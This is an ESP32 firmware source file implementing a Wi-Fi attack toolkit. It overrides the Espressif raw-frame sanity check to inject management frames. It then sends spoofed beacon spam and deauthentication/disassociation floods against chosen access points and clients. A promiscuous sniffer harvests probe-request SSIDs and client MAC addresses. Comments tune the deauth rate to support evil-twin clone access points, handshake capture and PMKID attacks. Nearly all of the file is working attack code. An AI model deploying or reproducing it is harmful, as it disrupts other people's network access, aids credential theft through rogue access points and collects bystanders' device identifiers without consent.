#include "net_raw.h"
#include "config.h"
#include "apclients.h"
#include <WiFi.h>
#include <ArduinoJson.h>
#include "esp_wifi.h"

// ---------------------------------------------------------------------------
// The Espressif SDK refuses to transmit raw deauth/disassoc management frames
// via esp_wifi_80211_tx() unless this sanity check passes. Overriding it to
// always-OK is the well-known way ESP32 deauther firmwares inject them.
// ---------------------------------------------------------------------------
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

// ===== Beacon spam =========================================================
static bool     s_beaconOn = false;
static uint32_t s_beaconUntil = 0;         // millis deadline, 0 = forever
static String   s_ssidList[32];
static int       s_ssidN = 0;

// 802.11 beacon frame template. Offsets patched at send time.
static uint8_t beaconTmpl[128] = {
  0x80, 0x00, 0x00, 0x00,                         // FC (beacon) + duration
  0xff, 0xff, 0xff, 0xff, 0xff, 0xff,             // addr1 dest (broadcast)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,             // addr2 src   (BSSID)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,             // addr3 bssid (BSSID)
  0x00, 0x00,                                     // seq
  0x83, 0x51, 0xf7, 0x8f, 0x0f, 0x00, 0x00, 0x00, // timestamp
  0x64, 0x00,                                     // beacon interval
  0x01, 0x04,                                     // capability (ESS)
  // tagged params appended dynamically
};

static void parseSsidList(const String& in) {
  s_ssidN = 0;
  int start = 0;
  String s = in;
  s.replace("\r", "\n");
  s.replace(",", "\n");
  while (start < (int)s.length() && s_ssidN < 32) {
    int nl = s.indexOf('\n', start);
    if (nl < 0) nl = s.length();
    String one = s.substring(start, nl);
    one.trim();
    if (one.length() > 0 && one.length() <= 32) s_ssidList[s_ssidN++] = one;
    start = nl + 1;
  }
}

static void sendBeacon(const String& ssid, int idx) {
  uint8_t pkt[128];
  memcpy(pkt, beaconTmpl, 36);
  // Stable per-index spoofed BSSID so each fake AP looks consistent across
  // beacons (derived deterministically from idx, not re-randomised each send).
  uint8_t bssid[6] = {0x02, 0x11, 0x22, (uint8_t)(idx + 1),
                      (uint8_t)(0xA0 + idx), (uint8_t)(0x10 + idx)};
  memcpy(&pkt[10], bssid, 6);
  memcpy(&pkt[16], bssid, 6);

  int p = 36;
  // SSID tag
  pkt[p++] = 0x00;
  pkt[p++] = ssid.length();
  memcpy(&pkt[p], ssid.c_str(), ssid.length());
  p += ssid.length();
  // Supported rates tag
  const uint8_t rates[] = {0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c};
  memcpy(&pkt[p], rates, sizeof(rates));
  p += sizeof(rates);
  // DS parameter set (channel)
  pkt[p++] = 0x03; pkt[p++] = 0x01; pkt[p++] = AP_CHANNEL;

  esp_wifi_80211_tx(WIFI_IF_AP, pkt, p, false);
}

void beaconStart(const String& ssids, uint32_t secs) {
  parseSsidList(ssids);
  if (s_ssidN == 0) return;
  s_beaconOn = true;
  s_beaconUntil = secs ? millis() + secs * 1000UL : 0;
}
void beaconStop()      { s_beaconOn = false; }
bool beaconRunning()   { return s_beaconOn; }
int  beaconCount()     { return s_ssidN; }

// ===== Deauth ==============================================================
static bool     s_deauthOn = false;
static uint32_t s_deauthUntil = 0;
static uint8_t  s_tgtBssid[6];
static uint8_t  s_tgtClient[6];
static uint8_t  s_tgtChan = 1;
static uint32_t s_deauthSent = 0;
static uint32_t s_deauthInterval = 100;   // ms between bursts (0 = every tick)
static uint32_t s_lastDeauth = 0;

// Let a caller (e.g. the evil-twin capture phase) pick a faster/slower rate:
// aggressive (0) forces more reconnects for handshake capture; gentle (~120ms)
// leaves a same-channel clone AP enough airtime to accept associations.
void deauthSetInterval(uint32_t ms) { s_deauthInterval = ms; }

static uint8_t deauthFrame[26] = {
  0xc0, 0x00, 0x00, 0x00,                 // FC (deauth) + duration
  0xff, 0xff, 0xff, 0xff, 0xff, 0xff,     // addr1 dest (client)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,     // addr2 src   (AP bssid)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,     // addr3 bssid (AP bssid)
  0x00, 0x00,                             // seq
  0x07, 0x00                              // reason code 7 (class-3 from non-assoc)
};

static void sendDeauthBurst() {
  // client -> AP and AP -> client, a few times
  for (int i = 0; i < 8; i++) {
    // AP -> client (deauth)
    memcpy(&deauthFrame[4],  s_tgtClient, 6);
    memcpy(&deauthFrame[10], s_tgtBssid, 6);
    memcpy(&deauthFrame[16], s_tgtBssid, 6);
    deauthFrame[0] = 0xc0;                        // deauth
    esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, sizeof(deauthFrame), false);
    // also send disassoc (subtype 0xa0)
    deauthFrame[0] = 0xa0;
    esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, sizeof(deauthFrame), false);
    s_deauthSent += 2;
  }
}

bool deauthStart(const String& bssid, uint8_t channel, const String& client, uint32_t secs) {
  if (!parseMac(bssid, s_tgtBssid)) return false;
  if (client.length() >= 17) { if (!parseMac(client, s_tgtClient)) return false; }
  else { for (int i = 0; i < 6; i++) s_tgtClient[i] = 0xff; } // broadcast
  s_tgtChan = channel ? channel : 1;
  esp_wifi_set_channel(s_tgtChan, WIFI_SECOND_CHAN_NONE);
  s_deauthOn = true;
  s_deauthUntil = secs ? millis() + secs * 1000UL : 0;
  return true;
}
void deauthStop() {
  s_deauthOn = false;
  esp_wifi_set_channel(AP_CHANNEL, WIFI_SECOND_CHAN_NONE); // restore panel channel
}
bool deauthRunning()   { return s_deauthOn; }
uint32_t deauthSent()  { return s_deauthSent; }

// ===== Sniffer / packet monitor ===========================================
static bool     s_sniffOn = false;
static uint32_t s_sniffUntil = 0;
static uint8_t  s_sniffChan = 0;        // 0 = hop
static uint32_t s_lastHop = 0;
static portMUX_TYPE s_mux = portMUX_INITIALIZER_UNLOCKED;

static uint32_t c_mgmt, c_data, c_ctrl, c_beacon, c_probe, c_deauth;
// Fixed-size storage: the sniffer RX callback runs in the Wi-Fi driver task
// while holding the portMUX spinlock (interrupts disabled). Heap allocation is
// unsafe in that state, so these are plain char buffers (no Arduino String /
// malloc) and addUnique only does strcmp/strncpy into them.
#define PROBE_SSID_W 33
#define CLIENT_MAC_W 18
static char s_probeSsids[20][PROBE_SSID_W]; static int s_probeN = 0;
static char s_clients[30][CLIENT_MAC_W];    static int s_clientN = 0;

// ---- per-BSSID client table (recon radar deep scan) ----
#define AP_CAP   32          // max distinct APs tracked in one sweep
#define STA_CAP  16          // max distinct clients counted per AP
static bool    s_apTrack = false;
static uint8_t s_apBssid[AP_CAP][6];
static uint8_t s_apSta[AP_CAP][STA_CAP][6];
static uint8_t s_apStaN[AP_CAP];
static int     s_apN = 0;

// Record a (bssid, sta) pair. Fixed arrays only — safe inside the RX spinlock.
static void apRecord(const uint8_t* bssid, const uint8_t* sta) {
  int ai = -1;
  for (int i = 0; i < s_apN; i++) if (memcmp(s_apBssid[i], bssid, 6) == 0) { ai = i; break; }
  if (ai < 0) {
    if (s_apN >= AP_CAP) return;
    ai = s_apN++; memcpy(s_apBssid[ai], bssid, 6); s_apStaN[ai] = 0;
  }
  for (int k = 0; k < s_apStaN[ai]; k++) if (memcmp(s_apSta[ai][k], sta, 6) == 0) return;
  if (s_apStaN[ai] < STA_CAP) { memcpy(s_apSta[ai][s_apStaN[ai]], sta, 6); s_apStaN[ai]++; }
}

static void addUnique(char* arr, int stride, int& n, int cap, const char* v) {
  for (int i = 0; i < n; i++) if (strcmp(arr + i * stride, v) == 0) return;
  if (n < cap) { strncpy(arr + n * stride, v, stride - 1); arr[n * stride + stride - 1] = 0; n++; }
}

static void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* d = p->payload;
  uint16_t L = p->rx_ctrl.sig_len;
  if (L < 2) return;                            // need at least the frame-control field
  uint8_t fc = d[0];
  uint8_t ftype = (fc >> 2) & 0x3;
  uint8_t fsub  = (fc >> 4) & 0xf;

  portENTER_CRITICAL(&s_mux);
  if (ftype == 0) {
    c_mgmt++;
    if (fsub == 8) c_beacon++;
    else if (fsub == 4) {                       // probe request
      c_probe++;
      if (L >= 16) {                            // addr2 (source MAC) in bounds
        char mac[18];
        snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
                 d[10], d[11], d[12], d[13], d[14], d[15]);
        addUnique((char*)s_clients, CLIENT_MAC_W, s_clientN, 30, mac);
      }
      if (L > 26 && d[24] == 0x00) {            // SSID tag
        int len = d[25];
        if (len > 0 && len <= 32 && 26 + len <= L) {
          char ss[33]; memcpy(ss, &d[26], len); ss[len] = 0;
          addUnique((char*)s_probeSsids, PROBE_SSID_W, s_probeN, 20, ss);
        }
      }
    }
    else if (fsub == 12 || fsub == 10) c_deauth++;   // deauth/disassoc
  } else if (ftype == 2) {
    c_data++;
    if (s_apTrack) {                            // recon radar: tally clients per BSSID
      uint8_t bs[6], st[6];
      if (apStaFromFrame(d, L, bs, st)) apRecord(bs, st);
    }
  }
  else c_ctrl++;
  portEXIT_CRITICAL(&s_mux);
}

void snifferStart(uint8_t channel, uint32_t secs) {
  portENTER_CRITICAL(&s_mux);
  c_mgmt = c_data = c_ctrl = c_beacon = c_probe = c_deauth = 0;
  s_probeN = 0; s_clientN = 0;
  s_apTrack = false; s_apN = 0;                 // plain sniffer: no per-BSSID tally
  portEXIT_CRITICAL(&s_mux);
  s_sniffChan = channel;
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_channel(channel ? channel : 1, WIFI_SECOND_CHAN_NONE);
  s_sniffOn = true;
  s_sniffUntil = secs ? millis() + secs * 1000UL : 0;
  s_lastHop = millis();
}
void snifferStop() {
  s_sniffOn = false;
  s_apTrack = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_channel(AP_CHANNEL, WIFI_SECOND_CHAN_NONE);
}
bool snifferRunning() { return s_sniffOn; }

// ---- Recon radar: per-BSSID client count ----
void apClientsStart(uint32_t secs) {
  snifferStart(0, secs);        // hop channels 1..13 (resets table + clears flag)
  portENTER_CRITICAL(&s_mux);
  s_apN = 0;
  s_apTrack = true;             // now record per-BSSID stations from data frames
  portEXIT_CRITICAL(&s_mux);
}

String apClientsJson() {
  static uint8_t bssid[AP_CAP][6]; static uint8_t staN[AP_CAP]; int apN;
  portENTER_CRITICAL(&s_mux);
  apN = s_apN;
  memcpy(bssid, s_apBssid, sizeof(bssid));
  memcpy(staN, s_apStaN, sizeof(staN));
  portEXIT_CRITICAL(&s_mux);

  JsonDocument doc;
  doc["done"] = !s_sniffOn;      // sweep finished when the sniffer has stopped
  doc["running"] = s_sniffOn;
  JsonArray aps = doc["aps"].to<JsonArray>();
  for (int i = 0; i < apN; i++) {
    char mac[18];
    snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
             bssid[i][0], bssid[i][1], bssid[i][2], bssid[i][3], bssid[i][4], bssid[i][5]);
    JsonObject o = aps.add<JsonObject>();
    o["bssid"] = mac;
    o["count"] = staN[i];
  }
  String out; serializeJson(doc, out); return out;
}

String snifferStatsJson() {
  // Snapshot the shared state under the spinlock into locals (no heap work here),
  // then build the JSON outside the critical section.
  uint32_t mgmt, data, ctrl, beacon, probe, deauth;
  static char probes[20][PROBE_SSID_W]; static char clients[30][CLIENT_MAC_W];
  int pN, cN;
  portENTER_CRITICAL(&s_mux);
  mgmt = c_mgmt; data = c_data; ctrl = c_ctrl;
  beacon = c_beacon; probe = c_probe; deauth = c_deauth;
  pN = s_probeN; cN = s_clientN;
  memcpy(probes, s_probeSsids, sizeof(probes));
  memcpy(clients, s_clients, sizeof(clients));
  portEXIT_CRITICAL(&s_mux);

  JsonDocument doc;
  doc["mgmt"] = mgmt; doc["data"] = data; doc["ctrl"] = ctrl;
  doc["beacon"] = beacon; doc["probe"] = probe; doc["deauth"] = deauth;
  JsonArray pr = doc["probeSsids"].to<JsonArray>();
  for (int i = 0; i < pN; i++) pr.add((const char*)probes[i]);
  JsonArray cl = doc["clients"].to<JsonArray>();
  for (int i = 0; i < cN; i++) cl.add((const char*)clients[i]);
  doc["channel"] = s_sniffChan;
  doc["running"] = s_sniffOn;
  String out; serializeJson(doc, out); return out;
}

// ===== Init + periodic work =================================================
void rawInit() {
  randomSeed(esp_random());
}

void rawTick() {
  uint32_t now = millis();

  // auto-stop expired timers
  if (s_beaconOn && s_beaconUntil && now > s_beaconUntil) beaconStop();
  if (s_deauthOn && s_deauthUntil && now > s_deauthUntil) deauthStop();
  if (s_sniffOn  && s_sniffUntil  && now > s_sniffUntil)  snifferStop();

  if (s_beaconOn) {
    for (int i = 0; i < s_ssidN; i++) sendBeacon(s_ssidList[i], i);
  }
  // Throttle deauth bursts: firing every tick (~3200 frames/s) saturates the
  // channel so hard that a cloned evil-twin AP on the same channel can't accept
  // associations. The interval is caller-tunable (see deauthSetInterval).
  if (s_deauthOn && now - s_lastDeauth >= s_deauthInterval) {
    sendDeauthBurst();
    s_lastDeauth = now;
  }
  // Hop channels only for a standalone hopping sniffer. If a deauth is pinning a
  // channel (deauth / PMKID / evil-twin all drive deauthStart), do not hop —
  // otherwise the radio is dragged off the target channel every 250 ms.
  if (s_sniffOn && s_sniffChan == 0 && !s_deauthOn && now - s_lastHop > 250) {
    static uint8_t ch = 1;
    ch = (ch % 13) + 1;
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    s_lastHop = now;
  }
}
